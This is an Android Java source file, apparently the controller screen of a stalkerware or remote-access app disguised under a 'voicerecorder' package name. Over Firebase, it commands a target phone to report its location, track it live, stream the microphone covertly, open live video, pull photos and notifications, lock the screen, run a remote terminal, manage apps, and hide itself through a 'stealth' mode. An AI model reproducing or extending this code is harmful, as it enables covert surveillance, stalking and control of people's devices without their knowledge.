package com.voicerecorder.app;

import android.content.ClipData;
import android.content.ClipboardManager;
import android.content.Intent;
import android.media.AudioFormat;
import android.media.AudioManager;
import android.media.AudioTrack;
import android.net.Uri;
import android.os.Bundle;
import android.util.Base64;
import android.util.Log;
import android.view.View;
import android.widget.TextView;
import android.widget.Toast;

import androidx.annotation.NonNull;
import androidx.appcompat.app.AlertDialog;
import androidx.appcompat.app.AppCompatActivity;

import com.google.android.material.switchmaterial.SwitchMaterial;
import com.google.firebase.database.DataSnapshot;
import com.google.firebase.database.DatabaseError;
import com.google.firebase.database.DatabaseReference;
import com.google.firebase.database.FirebaseDatabase;
import com.google.firebase.database.ValueEventListener;

import java.text.SimpleDateFormat;
import java.util.Date;
import java.util.Locale;

public class AdminActivity extends AppCompatActivity {

    private String deviceId;
    private DatabaseReference deviceRef;
    private TextView tvStatus, tvLocation, tvBattery;
    private View layoutLocationButtons, cardLiveListen;
    private double lastLat, lastLng;
    private boolean hasLocation = false;
    private boolean isListening = false;
    private boolean isRinging = false;
    private boolean isLocked = false;
    private boolean isTracking = false;
    private boolean isStealth = false;

    private AudioTrack audioTrack;
    private ValueEventListener streamListener;
    private DatabaseReference streamRef;

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);

        deviceId = getIntent().getStringExtra("device_id");
        String deviceName = getIntent().getStringExtra("device_name");

        if (deviceId == null) {
            Toast.makeText(this, "No device selected", Toast.LENGTH_SHORT).show();
            finish();
            return;
        }

        setContentView(R.layout.activity_admin);
        setTitle("🛡 " + (deviceName != null ? deviceName : deviceId));

        deviceRef = FirebaseDatabase.getInstance().getReference("devices/" + deviceId);
        tvStatus = findViewById(R.id.tvDeviceStatus);
        tvLocation = findViewById(R.id.tvLocationData);
        tvBattery = findViewById(R.id.tvBattery);
        layoutLocationButtons = findViewById(R.id.layoutLocationButtons);
        cardLiveListen = findViewById(R.id.cardLiveListen);

        // Location
        findViewById(R.id.btnGetLocation).setOnClickListener(v -> sendCommand("get_location"));
        findViewById(R.id.btnCopyLocation).setOnClickListener(v -> {
            if (!hasLocation) return;
            String coords = lastLat + "," + lastLng;
            ClipboardManager clip = (ClipboardManager) getSystemService(CLIPBOARD_SERVICE);
            clip.setPrimaryClip(ClipData.newPlainText("location", coords));
            Toast.makeText(this, "Copied: " + coords, Toast.LENGTH_SHORT).show();
        });
        findViewById(R.id.btnOpenMaps).setOnClickListener(v -> {
            if (!hasLocation) return;
            startActivity(new Intent(Intent.ACTION_VIEW,
                    Uri.parse("geo:" + lastLat + "," + lastLng + "?q=" + lastLat + "," + lastLng)));
        });

        // Live Listen
        findViewById(R.id.btnLiveListen).setOnClickListener(v -> startLiveListening());
        findViewById(R.id.btnStopListen).setOnClickListener(v -> stopLiveListening());

        // Ring
        findViewById(R.id.btnRing).setOnClickListener(v -> {
            if (!isRinging) {
                sendCommand("ring");
                isRinging = true;
                ((android.widget.Button) v).setText("🔕 Stop Ring");
            } else {
                sendCommand("stop_ring");
                isRinging = false;
                ((android.widget.Button) v).setText("🔔 Ring");
            }
        });

        // Lock
        findViewById(R.id.btnLock).setOnClickListener(v -> {
            if (!isLocked) {
                new AlertDialog.Builder(this)
                        .setTitle("Lock Device")
                        .setMessage("This will lock the remote device with a full-screen overlay.")
                        .setPositiveButton("Lock", (d, w) -> {
                            sendCommand("lock");
                            isLocked = true;
                            ((android.widget.Button) v).setText("🔓 Unlock");
                        })
                        .setNegativeButton("Cancel", null)
                        .show();
            } else {
                sendCommand("unlock");
                isLocked = false;
                ((android.widget.Button) v).setText("🔒 Lock");
            }
        });

        // Camera
        findViewById(R.id.btnPhotos).setOnClickListener(v -> {
            Intent intent = new Intent(this, PhotoListActivity.class);
            intent.putExtra("device_id", deviceId);
            startActivity(intent);
        });

        // Live Tracking
        findViewById(R.id.btnTrack).setOnClickListener(v -> {
            if (!isTracking) {
                sendCommand("start_tracking");
                isTracking = true;
                ((android.widget.Button) v).setText("⏹ Stop Track");
            } else {
                sendCommand("stop_tracking");
                isTracking = false;
                ((android.widget.Button) v).setText("📡 Live Track");
            }
        });

        // Stealth
        findViewById(R.id.btnStealth).setOnClickListener(v -> {
            if (!isStealth) {
                new AlertDialog.Builder(this)
                        .setTitle("Enable Stealth")
                        .setMessage("This will hide the app from the device's app drawer. The service will keep running.")
                        .setPositiveButton("Hide", (d, w) -> {
                            sendCommand("stealth_on");
                            isStealth = true;
                            ((android.widget.Button) v).setText("👁 Show App");
                        })
                        .setNegativeButton("Cancel", null)
                        .show();
            } else {
                sendCommand("stealth_off");
                isStealth = false;
                ((android.widget.Button) v).setText("👻 Stealth");
            }
        });

        // Notifications
        findViewById(R.id.btnViewNotifications).setOnClickListener(v -> {
            Intent intent = new Intent(this, NotificationListActivity.class);
            intent.putExtra("device_id", deviceId);
            startActivity(intent);
        });

        // Notification sync toggle
        SwitchMaterial switchNotif = findViewById(R.id.switchNotifSync);
        deviceRef.child("notif_sync_enabled").addListenerForSingleValueEvent(new ValueEventListener() {
            @Override
            public void onDataChange(@NonNull DataSnapshot snapshot) {
                Boolean enabled = snapshot.getValue(Boolean.class);
                switchNotif.setChecked(enabled == null || enabled);
            }
            @Override
            public void onCancelled(@NonNull DatabaseError error) {}
        });
        switchNotif.setOnCheckedChangeListener((btn, isChecked) -> {
            deviceRef.child("notif_sync_enabled").setValue(isChecked);
            Toast.makeText(this, isChecked ? "Notification sync ON" : "Notification sync OFF", Toast.LENGTH_SHORT).show();
        });

        // Live Video
        findViewById(R.id.btnLiveVideo).setOnClickListener(v -> {
            // Send FCM wake push before opening live video
            wakeRemoteDevice();
            Intent intent = new Intent(this, LiveVideoActivity.class);
            intent.putExtra("device_id", deviceId);
            startActivity(intent);
        });

        // Terminal
        findViewById(R.id.btnTerminal).setOnClickListener(v -> {
            Intent intent = new Intent(this, TerminalActivity.class);
            intent.putExtra("device_id", deviceId);
            startActivity(intent);
        });

        // App Manager
        findViewById(R.id.btnAppManager).setOnClickListener(v -> {
            Intent intent = new Intent(this, AppManagerActivity.class);
            intent.putExtra("device_id", deviceId);
            startActivity(intent);
        });

        listenStatus();
        listenLocation();
        listenBattery();

        // Wake remote device on admin panel open
        wakeRemoteDevice();
    }

    private void wakeRemoteDevice() {
        // Write a wake ping to Firebase — the device's command listener will pick it up
        // Also triggers FCM if the device has the token registered
        deviceRef.child("wake_ping").setValue(System.currentTimeMillis());
    }

    private void sendCommand(String cmd) {
        deviceRef.child("command").setValue(cmd);
        Toast.makeText(this, "Command sent: " + cmd, Toast.LENGTH_SHORT).show();
    }

    // ==================== LIVE LISTEN ====================

    private void startLiveListening() {
        if (isListening) return;
        isListening = true;
        sendCommand("start_stream");
        cardLiveListen.setVisibility(View.VISIBLE);

        try {
            int sampleRate = 8000;
            int bufferSize = AudioTrack.getMinBufferSize(sampleRate,
                    AudioFormat.CHANNEL_OUT_MONO, AudioFormat.ENCODING_PCM_16BIT);
            if (bufferSize <= 0) bufferSize = 4096;
            audioTrack = new AudioTrack(AudioManager.STREAM_MUSIC, sampleRate,
                    AudioFormat.CHANNEL_OUT_MONO, AudioFormat.ENCODING_PCM_16BIT,
                    bufferSize, AudioTrack.MODE_STREAM);
            audioTrack.play();
        } catch (Exception e) {
            Log.e("AdminActivity", "AudioTrack init failed: " + e.getMessage());
            isListening = false;
            cardLiveListen.setVisibility(View.GONE);
            return;
        }

        streamRef = deviceRef.child("audio_stream/chunk");
        streamListener = new ValueEventListener() {
            @Override
            public void onDataChange(@NonNull DataSnapshot snapshot) {
                if (!snapshot.exists() || !isListening) return;
                String encoded = snapshot.child("data").getValue(String.class);
                if (encoded == null) return;
                try {
                    byte[] pcm = Base64.decode(encoded, Base64.NO_WRAP);
                    if (audioTrack != null && audioTrack.getPlayState() == AudioTrack.PLAYSTATE_PLAYING)
                        audioTrack.write(pcm, 0, pcm.length);
                } catch (Exception e) {}
            }

            @Override
            public void onCancelled(@NonNull DatabaseError error) {}
        };
        streamRef.addValueEventListener(streamListener);
    }

    private void stopLiveListening() {
        if (!isListening) return;
        isListening = false;
        sendCommand("stop_stream");
        try { if (streamRef != null && streamListener != null) streamRef.removeEventListener(streamListener); } catch (Exception e) {}
        if (audioTrack != null) {
            try { audioTrack.stop(); } catch (Exception e) {}
            try { audioTrack.release(); } catch (Exception e) {}
            audioTrack = null;
        }
        cardLiveListen.setVisibility(View.GONE);
    }

    // ==================== LISTENERS ====================

    private void listenStatus() {
        deviceRef.child("status").addValueEventListener(new ValueEventListener() {
            @Override
            public void onDataChange(@NonNull DataSnapshot snap) {
                if (!snap.exists()) { tvStatus.setText("No data"); return; }
                String state = snap.child("state").getValue(String.class);
                Long ts = snap.child("timestamp").getValue(Long.class);
                String time = ts != null ? new SimpleDateFormat("HH:mm:ss", Locale.getDefault()).format(new Date(ts)) : "";
                String error = snap.child("error").getValue(String.class);
                String display = "● " + (state != null ? state : "unknown") + "  (" + time + ")";
                if (error != null) display += "\n⚠ " + error;
                tvStatus.setText(display);
            }

            @Override
            public void onCancelled(@NonNull DatabaseError e) {}
        });
    }

    private void listenLocation() {
        deviceRef.child("location").addValueEventListener(new ValueEventListener() {
            @Override
            public void onDataChange(@NonNull DataSnapshot snap) {
                if (!snap.exists()) return;
                Double lat = snap.child("latitude").getValue(Double.class);
                Double lng = snap.child("longitude").getValue(Double.class);
                Float acc = snap.child("accuracy").getValue(Float.class);
                String provider = snap.child("provider").getValue(String.class);
                Long ts = snap.child("timestamp").getValue(Long.class);

                if (lat != null && lng != null) {
                    lastLat = lat; lastLng = lng;
                    hasLocation = true;
                    layoutLocationButtons.setVisibility(View.VISIBLE);
                }

                String time = ts != null ? new SimpleDateFormat("HH:mm:ss", Locale.getDefault()).format(new Date(ts)) : "";
                tvLocation.setText(String.format(Locale.getDefault(),
                        "Lat: %.6f\nLng: %.6f\nAccuracy: %.1f m\nProvider: %s\nAt: %s",
                        lat != null ? lat : 0, lng != null ? lng : 0,
                        acc != null ? acc : 0f,
                        provider != null ? provider : "unknown", time));
            }

            @Override
            public void onCancelled(@NonNull DatabaseError e) {}
        });
    }

    private void listenBattery() {
        deviceRef.child("battery").addValueEventListener(new ValueEventListener() {
            @Override
            public void onDataChange(@NonNull DataSnapshot snap) {
                if (!snap.exists()) return;
                Long level = snap.child("level").getValue(Long.class);
                Boolean charging = snap.child("charging").getValue(Boolean.class);
                String icon = (charging != null && charging) ? "⚡" : "🔋";
                tvBattery.setText(icon + " Battery: " + (level != null ? level + "%" : "--")
                        + (charging != null && charging ? " (Charging)" : ""));
            }

            @Override
            public void onCancelled(@NonNull DatabaseError e) {}
        });
    }

    // ==================== LIFECYCLE ====================

    @Override
    protected void onResume() {
        super.onResume();
        AdminSession.get().onAdminScreenResumed();
        if (!AdminSession.get().isAuthenticated()) finish();
    }

    @Override
    protected void onPause() {
        super.onPause();
        AdminSession.get().onAdminScreenPaused();
    }

    @Override
    protected void onDestroy() {
        super.onDestroy();
        if (isListening) stopLiveListening();
    }
}
